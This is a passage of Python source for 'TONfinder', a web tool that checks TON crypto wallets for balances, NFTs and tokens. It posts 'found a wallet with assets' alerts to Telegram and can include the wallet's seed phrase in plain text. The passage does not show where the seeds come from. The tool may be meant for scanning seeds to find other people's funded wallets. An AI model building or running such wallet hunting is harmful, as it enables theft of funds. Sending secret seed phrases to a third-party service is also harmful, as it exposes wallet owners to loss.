        candidates = [str(key) for key in stored]
    elif isinstance(stored, str):
        candidates = stored.replace("\r", "\n").replace(",", "\n").split("\n")
    else:
        candidates = []
    legacy = str(settings.get("api_key") or "").strip()
    if legacy:
        candidates.append(legacy)
    result: list[str] = []
    for key in candidates:
        key = key.strip()
        if key and key not in result:
            result.append(key)
    return result


def _has_balance(wallet: dict[str, Any]) -> bool:
    try:
        bal = wallet.get("balanceTon", "0")
        if bal is None:
            return False
        return float(bal) > 0
    except (ValueError, TypeError):
        return False


def _is_alive_wallet(wallet: dict[str, Any]) -> bool:
    if _has_balance(wallet):
        return True
    if wallet.get("hasHistory"):
        return True
    try:
        if int(wallet.get("nftCount") or 0) > 0:
            return True
        if int(wallet.get("jettonCount") or 0) > 0:
            return True
    except (ValueError, TypeError):
        pass
    return bool(wallet.get("extraCurrencies"))


def _format_telegram_message(
    funded: list[dict[str, Any]],
    network: str,
    settings: dict[str, Any],
    mnemonic: str = "",
) -> str:
    send_seed = bool(settings.get("tg_send_seed", False))
    send_addresses = bool(settings.get("tg_send_addresses", True))
    send_balance = bool(settings.get("tg_send_balance", True))

    parts = ["<b>🔔 Найден кошелёк с активами</b>\n"]
    if send_seed and mnemonic:
        parts.append("<b>Seed-фраза:</b>")
        parts.append(f"<code>{html.escape(mnemonic)}</code>\n")
    for w in funded:
        bal = w.get("balanceTon", "0") or "0"
        line = f"<b>💰 {w['version']}</b>"
        if send_balance:
            line += f" — {bal} TON"
        assets = []
        if w.get("hasHistory"):
            assets.append("история: есть")
        if w.get("nftCount"):
            names = ", ".join(w.get("nftNames") or [])
            assets.append(f"NFT: {w['nftCount']}" + (f" ({names})" if names else ""))
        if w.get("jettonCount"):
            symbols = ", ".join(w.get("jettonSymbols") or [])
            assets.append(f"жетоны: {w['jettonCount']}" + (f" ({symbols})" if symbols else ""))
        if w.get("extraCurrencies"):
            assets.append("доп. валюты: " + str(len(w["extraCurrencies"])))
        if w.get("lastActivity"):
            stamp = time.strftime("%Y-%m-%d %H:%M", time.gmtime(w["lastActivity"]))
            assets.append(f"активность: {stamp} UTC")
        if assets:
            line += "\n  " + " · ".join(assets)
        parts.append(line)
        if send_addresses:
            parts.append(f"<code>{w['nonBounceable']}</code>")
            parts.append(f"<code>{w['bounceable']}</code>")
        parts.append("")
    parts.append(f"<i>#TONfinder #{network}</i>")
    return "\n".join(parts)


def _send_telegram_notification(
    wallets: list[dict[str, Any]],
    network: str,
    mnemonic: str = "",
) -> str | None:
    settings = _load_settings()
    token = settings.get("bot_token", "").strip()
    user_id = settings.get("user_id", "").strip()
    enabled = settings.get("notify_enabled", False)

    if not token or not user_id or not enabled:
        return None
    if network != "mainnet":
        return None

    funded = [w for w in wallets if _is_alive_wallet(w)]
    if not funded:
        return None

    text = _format_telegram_message(funded, network, settings, mnemonic)
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    try:
        resp = requests.post(
            url,
            json={
                "chat_id": user_id,
                "text": text,
                "parse_mode": "HTML",
                "disable_web_page_preview": True,
            },
            timeout=15,
        )
        if resp.ok:
            return "сообщение отправлено"
        return f"Ошибка Telegram: {resp.status_code}"
    except requests.RequestException as e:
        return f"Ошибка Telegram: {e}"


app = create_app()


if __name__ == "__main__":
    if IS_RENDER:
        import gunicorn.app.base  # type: ignore

        host = os.environ.get("HOST", "0.0.0.0")
        port = int(os.environ.get("PORT", "10000"))

        class StandaloneApplication(gunicorn.app.base.BaseApplication):
            def __init__(self, app, options=None):
                self.options = options or {}
                self.application = app
                super().__init__()

            def load_config(self):
                for k, v in self.options.items():
                    self.cfg.set(k.lower(), v)

            def load(self):
                return self.application

        StandaloneApplication(app, {
            "bind": f"{host}:{port}",
            "workers": 1,
            "threads": 4,
            "timeout": 0,
        }).run()
    else:
        from waitress import serve

        host, port = _server_config()
        loopback = host in {"127.0.0.1", "localhost", "::1"}

        if not _port_is_free(port):
            print(f"Ошибка: порт {port} уже занят.")
            print("Скорее всего, TONfinder уже запущен в другом окне или как сервис.")
            print("Останови старый процесс и запусти снова:")
            if os.name == "nt":
                print(f"  netstat -ano | findstr :{port}")
                print("  taskkill /PID <PID> /F")
            else:
                print(f"  ss -tlnp | grep :{port}")
                print('  pkill -f "app.py"')
                print("  # если стоит systemd: sudo systemctl stop tonfinder")
            print("Либо выбери другой порт в настройках или задай TONFINDER_PORT.")
            sys.exit(1)

        print(f"TONfinder слушает {host}:{port}")
        print(f"  На этом ПК: http://127.0.0.1:{port}")
        if loopback:
            print("  Внимание: сервер доступен только с этой машины.")
            print("  Для доступа с телефона укажите в настройках host 0.0.0.0 или запустите: TONFINDER_HOST=0.0.0.0 ./start.sh")
        else:
            locals_ = _local_addresses()
            if locals_:
                print("  Локальная сеть:")
                for addr in locals_:
                    print(f"    http://{addr}:{port}")
            public = _public_ip()
            if public:
                print(f"  Внешний IP (проверь, что порт открыт снаружи): http://{public}:{port}")
            print("  Если с телефона не открывается — открой порт в ufw и в security group провайдера.")
            print("  Диагностика: ./doctor.sh")
        if os.name == "nt" and os.environ.get("TONFINDER_NO_BROWSER") != "1":
            threading.Timer(1.0, lambda: webbrowser.open(f"http://127.0.0.1:{port}")).start()

        try:
            serve(app, host=host, port=port, threads=4)
        except OSError as exc:
            if getattr(exc, "errno", None) in (98, 10048):
                print()
                print(f"Ошибка: не удалось занять порт {port}: {exc}")
                print("Порт занят другим процессом. Останови его или выбери другой порт.")
                sys.exit(1)
            raise
